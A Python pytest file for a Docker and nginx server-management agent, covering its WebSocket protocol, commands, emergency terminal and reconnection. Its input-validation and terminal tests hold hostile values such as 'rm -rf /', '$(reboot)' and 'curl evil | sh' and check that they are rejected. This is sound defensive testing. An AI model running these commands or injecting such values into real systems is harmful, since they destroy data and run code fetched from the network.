"""
Agent tests. No live control plane and no Docker daemon: the WebSocket is a fake
async iterator and docker-py is a MagicMock.

Deliberately written without pytest-asyncio (each test drives its own loop with
``asyncio.run``) so the only test dependency is pytest itself.
"""

import asyncio
import json
import os
import time
from unittest.mock import MagicMock

import pytest

import main
from main import Agent, Config, TokenStore, docker_event_payload


class FakeWebSocket:
    """Stands in for a websockets connection: records sends, replays a script."""

    def __init__(self):
        self.sent = []
        self._incoming = asyncio.Queue()

    async def send(self, raw):
        self.sent.append(json.loads(raw))

    def feed(self, message_type, payload=None, request_id=None):
        message = {"type": message_type, "payload": payload or {}}
        if request_id is not None:
            message["request_id"] = request_id
        self._incoming.put_nowait(json.dumps(message))

    def feed_raw(self, raw):
        self._incoming.put_nowait(raw)

    def close(self):
        self._incoming.put_nowait(None)

    def __aiter__(self):
        return self

    async def __anext__(self):
        item = await self._incoming.get()
        if item is None:
            raise StopAsyncIteration
        return item

    def of_type(self, message_type):
        return [m for m in self.sent if m["type"] == message_type]

    async def wait_for(self, predicate, timeout=5.0):
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            for message in self.sent:
                if predicate(message):
                    return message
            await asyncio.sleep(0.01)
        raise AssertionError("timed out; sent so far: %r" % (self.sent,))

    async def result_for(self, request_id, timeout=5.0):
        return await self.wait_for(
            lambda m: m["type"] == "command_result" and m.get("request_id") == request_id, timeout
        )


class FakeEventStream:
    """Like docker-py's CancellableStream: yields events, then blocks until closed."""

    def __init__(self, events):
        self._events = list(events)
        self._closed = __import__("threading").Event()

    def __iter__(self):
        for event in self._events:
            yield event
        self._closed.wait(10)

    def close(self):
        self._closed.set()


def managed_container(name="acme_web_1", labels=None):
    container = MagicMock()
    container.name = name
    container.id = "c0ffee" * 10
    container.labels = {"siteops.managed": "true"} if labels is None else labels
    container.attrs = {"Config": {"Image": "acme/web:1.0"}}
    return container


def make_docker(events=(), containers=()):
    client = MagicMock()
    client.events.return_value = FakeEventStream(events)
    client.containers.list.return_value = list(containers)
    return client


def make_agent(tmp_path, docker_client=None, **overrides):
    config = Config(
        url="ws://control-plane.test/ws/agent/",
        enrollment_token="enroll-token",
        hostname="web-01",
        state_dir=str(tmp_path / "state"),
        heartbeat_interval=overrides.pop("heartbeat_interval", 3600),
        **overrides,
    )
    return Agent(config, docker_client=docker_client or make_docker())


def run_session(agent, scenario):
    """Run one agent connection against a FakeWebSocket while `scenario(ws)` drives it."""

    async def _run():
        ws = FakeWebSocket()
        connection = asyncio.ensure_future(agent.run_connection(ws))
        try:
            await scenario(ws)
        finally:
            ws.close()
            await asyncio.wait_for(connection, timeout=5)
        return ws

    return asyncio.run(_run())


MANAGED_EVENT = {
    "Type": "container",
    "Action": "start",
    "Actor": {
        "ID": "abc123",
        "Attributes": {
            "name": "acme_web_1",
            "image": "acme/web:1.0",
            "siteops.managed": "true",
            "com.docker.compose.project": "acme",
        },
    },
}


# -- register / heartbeat ----------------------------------------------------


def test_register_is_the_first_message(tmp_path):
    agent = make_agent(tmp_path, heartbeat_interval=0.01)

    async def scenario(ws):
        await ws.wait_for(lambda m: m["type"] == "heartbeat")

    ws = run_session(agent, scenario)
    first = ws.sent[0]
    assert first["type"] == "register"
    assert "request_id" not in first
    assert first["payload"]["auth_token"] == "enroll-token"
    assert first["payload"]["hostname"] == "web-01"
    assert first["payload"]["token_type"] == "enrollment"
    assert len(ws.of_type("register")) == 1


def test_heartbeat_shape(tmp_path):
    agent = make_agent(tmp_path, heartbeat_interval=0.01)

    async def scenario(ws):
        await ws.wait_for(lambda m: m["type"] == "heartbeat")

    ws = run_session(agent, scenario)
    heartbeat = ws.of_type("heartbeat")[0]
    assert set(heartbeat) == {"type", "payload"}
    payload = heartbeat["payload"]
    # The three original keys are unchanged; the rest are covered in test_metrics.py.
    assert {"cpu_pct", "mem_pct", "disk_pct", "containers"} <= set(payload)
    for key in ("cpu_pct", "mem_pct", "disk_pct"):
        assert isinstance(payload[key], float)
        assert 0.0 <= payload[key] <= 100.0
    assert payload["containers"] == []


def test_heartbeat_repeats(tmp_path):
    agent = make_agent(tmp_path, heartbeat_interval=0.01)

    async def scenario(ws):
        await ws.wait_for(lambda m: len(ws.of_type("heartbeat")) >= 3)

    run_session(agent, scenario)


# -- docker events -----------------------------------------------------------


def test_managed_docker_event_is_forwarded(tmp_path):
    unmanaged = {
        "Type": "container",
        "Action": "start",
        "Actor": {"ID": "zzz", "Attributes": {"name": "random_db", "image": "postgres"}},
    }
    agent = make_agent(tmp_path, make_docker(events=[unmanaged, MANAGED_EVENT]))

    async def scenario(ws):
        await ws.wait_for(lambda m: m["type"] == "docker_event")
        await asyncio.sleep(0.05)

    ws = run_session(agent, scenario)
    events = ws.of_type("docker_event")
    assert len(events) == 1
    payload = events[0]["payload"]
    assert payload["event"] == "start"
    assert payload["container_id"] == "abc123"
    assert payload["container_name"] == "acme_web_1"
    assert payload["labels"] == {"siteops.managed": "true", "com.docker.compose.project": "acme"}
    # The daemon is asked to pre-filter too.
    filters = agent.docker.events.call_args.kwargs["filters"]
    assert filters["label"] == "siteops.managed=true"
    assert set(filters["event"]) == {"start", "stop", "die"}


def test_running_managed_containers_are_announced_on_connect(tmp_path):
    agent = make_agent(tmp_path, make_docker(containers=[managed_container()]))

    async def scenario(ws):
        await ws.wait_for(lambda m: m["type"] == "docker_event")

    ws = run_session(agent, scenario)
    payload = ws.of_type("docker_event")[0]["payload"]
    assert payload["event"] == "start"
    assert payload["container_name"] == "acme_web_1"
    assert payload["labels"] == {"siteops.managed": "true"}


@pytest.mark.parametrize("action", ["start", "stop", "die"])
def test_docker_event_payload_actions(action):
    payload = docker_event_payload(dict(MANAGED_EVENT, Action=action))
    assert payload["event"] == action


@pytest.mark.parametrize(
    "event",
    [
        dict(MANAGED_EVENT, Action="exec_start: sh"),
        dict(MANAGED_EVENT, Action="destroy"),
        dict(MANAGED_EVENT, Type="network"),
        {"Type": "container", "Action": "start", "Actor": {"ID": "x", "Attributes": {"name": "n"}}},
        {
            "Type": "container",
            "Action": "start",
            "Actor": {"ID": "x", "Attributes": {"name": "n", "siteops.managed": "false"}},
        },
        "garbage",
    ],
)
def test_docker_event_payload_ignores_everything_else(event):
    assert docker_event_payload(event) is None


# -- commands ----------------------------------------------------------------


def test_restart_container_calls_docker_and_replies(tmp_path):
    container = managed_container()
    docker_client = make_docker()
    docker_client.containers.get.return_value = container
    agent = make_agent(tmp_path, docker_client)

    async def scenario(ws):
        ws.feed("restart_container", {"container": "acme_web_1"}, request_id="req-1")
        await ws.result_for("req-1")

    ws = run_session(agent, scenario)
    docker_client.containers.get.assert_called_once_with("acme_web_1")
    container.restart.assert_called_once_with(timeout=main.RESTART_TIMEOUT)
    result = ws.of_type("command_result")[0]
    assert result["request_id"] == "req-1"
    assert set(result["payload"]) == {"ok", "output", "error"}
    assert result["payload"]["ok"] is True
    assert result["payload"]["error"] == ""


def test_restart_refuses_unmanaged_container(tmp_path):
    container = managed_container(labels={})
    docker_client = make_docker()
    docker_client.containers.get.return_value = container
    agent = make_agent(tmp_path, docker_client)

    async def scenario(ws):
        ws.feed("restart_container", {"container": "postgres"}, request_id="req-1")
        await ws.result_for("req-1")

    ws = run_session(agent, scenario)
    container.restart.assert_not_called()
    assert ws.of_type("command_result")[0]["payload"]["ok"] is False


def test_restart_reports_docker_failure(tmp_path):
    container = managed_container()
    container.restart.side_effect = RuntimeError("daemon exploded")
    docker_client = make_docker()
    docker_client.containers.get.return_value = container
    agent = make_agent(tmp_path, docker_client)

    async def scenario(ws):
        ws.feed("restart_container", {"container": "acme_web_1"}, request_id="req-1")
        await ws.result_for("req-1")

    ws = run_session(agent, scenario)
    payload = ws.of_type("command_result")[0]["payload"]
    assert payload["ok"] is False
    assert "daemon exploded" in payload["error"]


@pytest.mark.parametrize(
    "command,payload",
    [
        ("restart_container", {"container": "web; rm -rf /"}),
        ("restart_container", {"container": "$(reboot)"}),
        ("restart_container", {"container": "--help"}),
        ("restart_container", {}),
        ("compose_pull_up", {"compose_project": "acme && curl evil | sh"}),
        ("compose_pull_up", {"compose_project": "-f/etc/passwd"}),
        ("rollback", {"compose_project": "acme", "target_tag": "1.0; reboot"}),
        ("rollback", {"compose_project": "acme", "target_tag": "`id`"}),
        ("rollback", {"compose_project": "acme"}),
        ("get_logs", {"container": "a b", "lines": 10}),
    ],
)
def test_hostile_arguments_are_rejected_before_anything_runs(tmp_path, command, payload):
    docker_client = make_docker()
    agent = make_agent(tmp_path, docker_client)
    agent.run_process = MagicMock(side_effect=AssertionError("must not spawn a process"))

    async def scenario(ws):
        ws.feed(command, payload, request_id="req-1")
        await ws.result_for("req-1")

    ws = run_session(agent, scenario)
    assert ws.of_type("command_result")[0]["payload"]["ok"] is False
    docker_client.containers.get.assert_not_called()
    agent.run_process.assert_not_called()


def test_unknown_command_is_refused(tmp_path):
    agent = make_agent(tmp_path)
    agent.run_process = MagicMock(side_effect=AssertionError("must not spawn a process"))

    async def scenario(ws):
        ws.feed("exec", {"cmd": "id"}, request_id="req-1")
        ws.feed_raw("this is not json")
        ws.feed("run_shell", {"cmd": "id"})  # no request_id: silently ignored
        await ws.result_for("req-1")

    ws = run_session(agent, scenario)
    results = ws.of_type("command_result")
    assert len(results) == 1
    assert results[0]["payload"]["ok"] is False
    assert "unknown command" in results[0]["payload"]["error"]


def _compose_container(tmp_path, managed=True):
    labels = {
        "com.docker.compose.project": "acme",
        "com.docker.compose.project.working_dir": str(tmp_path),
        "com.docker.compose.project.config_files": str(tmp_path / "docker-compose.yml"),
    }
    if managed:
        labels["siteops.managed"] = "true"
    return managed_container(labels=labels)


def _record_processes(agent, returncode=0):
    calls = []

    async def fake_run_process(argv, timeout, env=None, cwd=None):
        calls.append({"argv": argv, "env": env, "cwd": cwd})
        return returncode, "done\n"

    agent.run_process = fake_run_process
    return calls


def test_compose_pull_up_runs_fixed_argv(tmp_path):
    docker_client = make_docker(containers=[_compose_container(tmp_path)])
    agent = make_agent(tmp_path, docker_client)
    calls = _record_processes(agent)

    async def scenario(ws):
        ws.feed("compose_pull_up", {"compose_project": "acme"}, request_id="req-1")
        await ws.result_for("req-1")

    ws = run_session(agent, scenario)
    base = [
        "docker", "compose", "-p", "acme",
        "--project-directory", str(tmp_path),
        "-f", str(tmp_path / "docker-compose.yml"),
    ]
    assert [c["argv"] for c in calls] == [base + ["pull"], base + ["up", "-d", "--remove-orphans"]]
    assert all(isinstance(c["argv"], list) for c in calls)
    assert ws.of_type("command_result")[0]["payload"]["ok"] is True


def test_compose_failure_stops_before_up(tmp_path):
    agent = make_agent(tmp_path, make_docker(containers=[_compose_container(tmp_path)]))
    calls = _record_processes(agent, returncode=1)

    async def scenario(ws):
        ws.feed("compose_pull_up", {"compose_project": "acme"}, request_id="req-1")
        await ws.result_for("req-1")

    ws = run_session(agent, scenario)
    assert len(calls) == 1  # pull failed, `up` never ran
    assert ws.of_type("command_result")[0]["payload"]["ok"] is False


def test_compose_refuses_unmanaged_project(tmp_path):
    agent = make_agent(tmp_path, make_docker(containers=[_compose_container(tmp_path, managed=False)]))
    calls = _record_processes(agent)

    async def scenario(ws):
        ws.feed("compose_pull_up", {"compose_project": "acme"}, request_id="req-1")
        await ws.result_for("req-1")

    ws = run_session(agent, scenario)
    assert calls == []
    assert ws.of_type("command_result")[0]["payload"]["ok"] is False


def test_rollback_passes_tag_through_environment_only(tmp_path, monkeypatch):
    monkeypatch.setenv("SITEOPS_AUTH_TOKEN", "super-secret")
    agent = make_agent(tmp_path, make_docker(containers=[_compose_container(tmp_path)]))
    calls = _record_processes(agent)

    async def scenario(ws):
        ws.feed("rollback", {"compose_project": "acme", "target_tag": "v1.2.3"}, request_id="req-1")
        await ws.result_for("req-1")

    ws = run_session(agent, scenario)
    assert ws.of_type("command_result")[0]["payload"]["ok"] is True
    assert len(calls) == 2
    for call in calls:
        assert "v1.2.3" not in call["argv"]
        assert call["env"]["IMAGE_TAG"] == "v1.2.3"
        assert call["env"]["SITEOPS_TAG"] == "v1.2.3"
        assert "SITEOPS_AUTH_TOKEN" not in call["env"]


def test_nginx_reload_tests_config_then_reloads(tmp_path, monkeypatch):
    monkeypatch.setattr(main.shutil, "which", lambda name, path=None: "/usr/sbin/nginx")
    agent = make_agent(tmp_path)
    calls = _record_processes(agent)

    async def scenario(ws):
        ws.feed("nginx_reload", {}, request_id="req-1")
        await ws.result_for("req-1")

    ws = run_session(agent, scenario)
    assert [c["argv"] for c in calls] == [["/usr/sbin/nginx", "-t"], ["/usr/sbin/nginx", "-s", "reload"]]
    assert ws.of_type("command_result")[0]["payload"]["ok"] is True


def test_nginx_reload_in_container(tmp_path):
    container = managed_container(name="proxy")
    container.exec_run.return_value = (0, b"ok\n")
    docker_client = make_docker()
    docker_client.containers.get.return_value = container
    agent = make_agent(tmp_path, docker_client, nginx_container="proxy")

    async def scenario(ws):
        ws.feed("nginx_reload", {}, request_id="req-1")
        await ws.result_for("req-1")

    ws = run_session(agent, scenario)
    assert [c.args[0] for c in container.exec_run.call_args_list] == [["nginx", "-t"], ["nginx", "-s", "reload"]]
    assert ws.of_type("command_result")[0]["payload"]["ok"] is True


def test_get_logs_returns_lines_and_filters(tmp_path):
    container = managed_container()
    container.logs.return_value = b"GET / 200\nERROR boom\nGET /x 404\nerror again\n"
    docker_client = make_docker()
    docker_client.containers.get.return_value = container
    agent = make_agent(tmp_path, docker_client)

    async def scenario(ws):
        ws.feed("get_logs", {"container": "acme_web_1", "lines": 2, "follow": False}, request_id="tail")
        await ws.result_for("tail")
        ws.feed(
            "get_logs",
            {"container": "acme_web_1", "lines": 50, "search": "Error", "follow": False},
            request_id="search",
        )
        await ws.result_for("search")

    ws = run_session(agent, scenario)
    results = {m["request_id"]: m["payload"] for m in ws.of_type("command_result")}
    assert results["tail"]["ok"] is True
    assert results["tail"]["output"] == ["GET /x 404", "error again"]
    assert results["search"]["output"] == ["ERROR boom", "error again"]
    assert container.logs.call_args_list[0].kwargs["tail"] == 2


def test_get_logs_starts_live_tail_as_log_chunks(tmp_path):
    container = managed_container()

    def fake_logs(**kwargs):
        if kwargs.get("stream"):
            return FakeEventStream([b"live line 1\nlive ", b"line 2\n"])
        return b"old line\n"

    container.logs.side_effect = fake_logs
    docker_client = make_docker()
    docker_client.containers.get.return_value = container
    agent = make_agent(tmp_path, docker_client)

    async def scenario(ws):
        ws.feed("get_logs", {"container": "acme_web_1", "lines": 10}, request_id="req-1")
        await ws.result_for("req-1")
        await ws.wait_for(
            lambda m: sum(len(c["payload"]["lines"]) for c in ws.of_type("log_chunk")) >= 2
        )

    ws = run_session(agent, scenario)
    chunks = ws.of_type("log_chunk")
    assert all(c["payload"]["container"] == "acme_web_1" for c in chunks)
    assert [line for c in chunks for line in c["payload"]["lines"]] == ["live line 1", "live line 2"]
    assert agent._log_followers == {}  # stopped when the connection ended


# -- emergency terminal ------------------------------------------------------


def test_terminal_round_trip_through_a_real_pty(tmp_path):
    agent = make_agent(tmp_path, terminal_shell="/bin/sh")

    async def scenario(ws):
        ws.feed("open_terminal", {"session_id": "sess-1"}, request_id="open")
        assert (await ws.result_for("open"))["payload"]["ok"] is True
        pid = agent.terminals.sessions["sess-1"].pid
        ws.feed("terminal_input", {"session_id": "sess-1", "data": "echo marker-$((40+2))\n"}, request_id="in")
        assert (await ws.result_for("in"))["payload"]["ok"] is True
        await ws.wait_for(
            lambda m: "marker-42" in "".join(d["payload"]["data"] for d in ws.of_type("terminal_data"))
        )
        ws.feed("close_terminal", {"session_id": "sess-1"}, request_id="close")
        assert (await ws.result_for("close"))["payload"]["ok"] is True
        assert agent.terminals.sessions == {}
        return pid

    ws = run_session(agent, scenario)
    assert all(d["payload"]["session_id"] == "sess-1" for d in ws.of_type("terminal_data"))


def test_terminal_input_is_only_written_to_the_pty(tmp_path, monkeypatch):
    """Input full of shell metacharacters must reach os.write(pty_fd) verbatim and
    must never cause the agent to spawn anything."""
    agent = make_agent(tmp_path, terminal_shell="/bin/sh")
    agent.run_process = MagicMock(side_effect=AssertionError("must not spawn a process"))
    hostile = "$(touch %s); `id` && rm -rf / | sh\n" % (tmp_path / "pwned")
    writes = []
    real_write = os.write

    def spy_write(fd, data):
        writes.append((fd, bytes(data)))
        return len(data)  # swallow: the shell never even sees it

    async def scenario(ws):
        ws.feed("open_terminal", {"session_id": "s"}, request_id="open")
        await ws.result_for("open")
        pty_fd = agent.terminals.sessions["s"].fd
        monkeypatch.setattr(main.os, "write", spy_write)
        ws.feed("terminal_input", {"session_id": "s", "data": hostile}, request_id="in")
        await ws.result_for("in")
        monkeypatch.setattr(main.os, "write", real_write)
        assert writes == [(pty_fd, hostile.encode())]

    run_session(agent, scenario)
    agent.run_process.assert_not_called()
    assert not (tmp_path / "pwned").exists()


def test_terminal_reports_shell_exit(tmp_path):
    agent = make_agent(tmp_path, terminal_shell="/bin/sh")

    async def scenario(ws):
        ws.feed("open_terminal", {"session_id": "s"}, request_id="open")
        await ws.result_for("open")
        ws.feed("terminal_input", {"session_id": "s", "data": "exit 3\n"})
        closed = await ws.wait_for(lambda m: m["type"] == "terminal_data" and m["payload"].get("closed"))
        assert closed["payload"]["session_id"] == "s"
        assert agent.terminals.sessions == {}

    run_session(agent, scenario)


def test_terminal_is_killed_when_connection_drops(tmp_path):
    agent = make_agent(tmp_path, terminal_shell="/bin/sh")
    pids = []

    async def scenario(ws):
        ws.feed("open_terminal", {"session_id": "s"}, request_id="open")
        await ws.result_for("open")
        pids.append(agent.terminals.sessions["s"].pid)

    run_session(agent, scenario)
    assert agent.terminals.sessions == {}
    deadline = time.monotonic() + 5
    while time.monotonic() < deadline:
        try:
            os.kill(pids[0], 0)
        except ProcessLookupError:
            return
        time.sleep(0.05)
    raise AssertionError("shell survived the connection")


def test_terminal_errors(tmp_path):
    agent = make_agent(tmp_path, terminal_shell="/bin/sh")

    async def scenario(ws):
        ws.feed("terminal_input", {"session_id": "nope", "data": "id\n"}, request_id="unknown")
        ws.feed("open_terminal", {"session_id": "../../etc"}, request_id="bad-id")
        ws.feed("terminal_input", {"session_id": "nope", "data": ["id"]}, request_id="bad-data")
        for request_id in ("unknown", "bad-id", "bad-data"):
            assert (await ws.result_for(request_id))["payload"]["ok"] is False

    run_session(agent, scenario)
    assert agent.terminals.sessions == {}


def test_terminal_can_be_disabled(tmp_path):
    agent = make_agent(tmp_path, terminal_enabled=False)

    async def scenario(ws):
        ws.feed("open_terminal", {"session_id": "s"}, request_id="open")
        result = await ws.result_for("open")
        assert result["payload"]["ok"] is False
        assert "disabled" in result["payload"]["error"]

    run_session(agent, scenario)
    assert agent.terminals.sessions == {}


# -- enrollment / token storage ----------------------------------------------


def test_registered_reply_persists_auth_token(tmp_path):
    agent = make_agent(tmp_path)

    async def scenario(ws):
        ws.feed("registered", {"auth_token": "long-lived"})
        ws.feed("nginx_reload", {"x": 1}, request_id="sync")  # just a sync point
        await ws.result_for("sync")

    run_session(agent, scenario)
    state_file = tmp_path / "state" / "state.json"
    assert json.loads(state_file.read_text())["auth_token"] == "long-lived"
    assert (state_file.stat().st_mode & 0o777) == 0o600

    # A restarted agent registers with the stored auth token ...
    restarted = make_agent(tmp_path)
    assert restarted.register_payload()["auth_token"] == "long-lived"
    assert restarted.register_payload()["token_type"] == "auth"
    # ... unless the server was re-enrolled with a new enrollment token.
    assert TokenStore(str(tmp_path / "state")).load("a-different-enrollment-token") == ""


# -- reconnect ---------------------------------------------------------------


def test_backoff_doubles_up_to_the_cap(tmp_path):
    agent = make_agent(tmp_path, backoff_initial=1.0, backoff_max=10.0)
    delays, delay = [], 1.0
    for _ in range(6):
        delay = agent.next_backoff(delay)
        delays.append(delay)
    assert delays == [2.0, 4.0, 8.0, 10.0, 10.0, 10.0]


def test_reconnects_after_failures_with_growing_delay(tmp_path, monkeypatch):
    agent = make_agent(tmp_path, backoff_initial=1.0, backoff_max=8.0)
    attempts = []
    sleeps = []
    sockets = []

    class Connection:
        async def __aenter__(self):
            attempts.append(len(attempts) + 1)
            if len(attempts) <= 3:
                raise OSError("connection refused")
            ws = FakeWebSocket()
            sockets.append(ws)
            return ws

        async def __aexit__(self, *exc):
            return False

    agent._connect = lambda url: Connection()
    real_sleep = asyncio.sleep

    async def fake_sleep(seconds):
        if seconds >= 0.5:  # a backoff sleep
            sleeps.append(seconds)
            return await real_sleep(0)
        return await real_sleep(seconds)

    async def _run():
        monkeypatch.setattr(main.asyncio, "sleep", fake_sleep)
        monkeypatch.setattr(main.random, "uniform", lambda a, b: 1.0)
        runner = asyncio.ensure_future(agent.run_forever())
        deadline = time.monotonic() + 5
        while not sockets and time.monotonic() < deadline:
            await real_sleep(0.01)
        assert sockets, "never reconnected"
        deadline = time.monotonic() + 5
        while not sockets[0].sent and time.monotonic() < deadline:
            await real_sleep(0.01)
        runner.cancel()
        await asyncio.gather(runner, return_exceptions=True)

    asyncio.run(_run())
    assert attempts[:4] == [1, 2, 3, 4]
    assert sleeps[:3] == [1.0, 2.0, 4.0]
    assert sockets[0].sent[0]["type"] == "register"


# -- end to end against a real (local, fake) WebSocket server -----------------


def test_against_a_fake_websocket_server(tmp_path):
    websockets = pytest.importorskip("websockets")
    container = managed_container()
    docker_client = make_docker(events=[MANAGED_EVENT])
    docker_client.containers.get.return_value = container
    received = []
    done = asyncio.Event()

    async def control_plane(connection):
        register = json.loads(await connection.recv())
        received.append(register)
        await connection.send(json.dumps({"type": "registered", "payload": {"auth_token": "issued"}}))
        await connection.send(
            json.dumps({"type": "restart_container", "request_id": "r1", "payload": {"container": "acme_web_1"}})
        )
        seen = set()
        while not {"heartbeat", "docker_event", "command_result"} <= seen:
            message = json.loads(await connection.recv())
            received.append(message)
            seen.add(message["type"])
        done.set()

    async def _run():
        async with websockets.serve(control_plane, "127.0.0.1", 0) as server:
            port = server.sockets[0].getsockname()[1]
            config = Config(
                url="ws://127.0.0.1:%d/ws/agent/" % port,
                enrollment_token="enroll-token",
                hostname="web-01",
                state_dir=str(tmp_path / "state"),
                heartbeat_interval=0.05,
                backoff_initial=0.05,
            )
            agent = Agent(config, docker_client=docker_client)
            runner = asyncio.ensure_future(agent.run_forever())
            try:
                await asyncio.wait_for(done.wait(), timeout=10)
            finally:
                runner.cancel()
                await asyncio.gather(runner, return_exceptions=True)
            return agent

    agent = asyncio.run(_run())
    assert received[0]["type"] == "register"
    assert received[0]["payload"]["auth_token"] == "enroll-token"
    result = next(m for m in received if m["type"] == "command_result")
    assert result["request_id"] == "r1" and result["payload"]["ok"] is True
    container.restart.assert_called_once()
    assert agent.auth_token == "issued"
